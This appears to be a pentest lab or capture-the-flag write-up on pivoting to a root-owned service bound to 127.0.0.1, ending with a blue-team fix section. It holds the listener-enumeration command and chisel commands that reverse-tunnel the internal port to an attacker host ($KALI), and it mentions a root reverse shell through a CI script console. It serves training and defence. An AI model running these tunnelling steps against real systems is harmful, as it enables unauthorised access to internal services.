# Internal-Service Pivot (Tunnelling)

The escalation path was a service listening **only on `127.0.0.1`** — invisible to the
external scan and to `sudo -l`. I had to surface it locally, then tunnel to it. 1 box, but
an important reflex.

## Surface it

```bash
ss -tlnp            # services bound to 127.0.0.1 only
# (pspy also catches root-owned local services)
```

When `sudo -l` is empty for a lateral user, this is where I go next — a root-owned service
on loopback is a common, high-impact miss.

## Tunnel out with chisel

[chisel](https://github.com/jpillora/chisel) — server on Kali, client on the target,
reverse port-forward the internal port back to the attacker:

```bash
# Kali:
./chisel server -p 9001 --reverse
# Target:
./chisel client $KALI:9001 R:8080:127.0.0.1:8080
# now hit http://127.0.0.1:8080 from Kali and exploit it locally (it runs as root)
```

On the host where this applied, the internal service was a CI server: its admin secret was
read via a CVE, and a script-console reverse shell ran as root.

## Root cause & fix

A privileged internal service assumed safe because it's loopback-only — but loopback isn't
a trust boundary once any local foothold exists.

**Fix (blue team):** harden and patch internal services like external ones; authenticate
them; don't run them as root; restrict local egress and monitor for tunnelling tools and
unexpected outbound sessions.
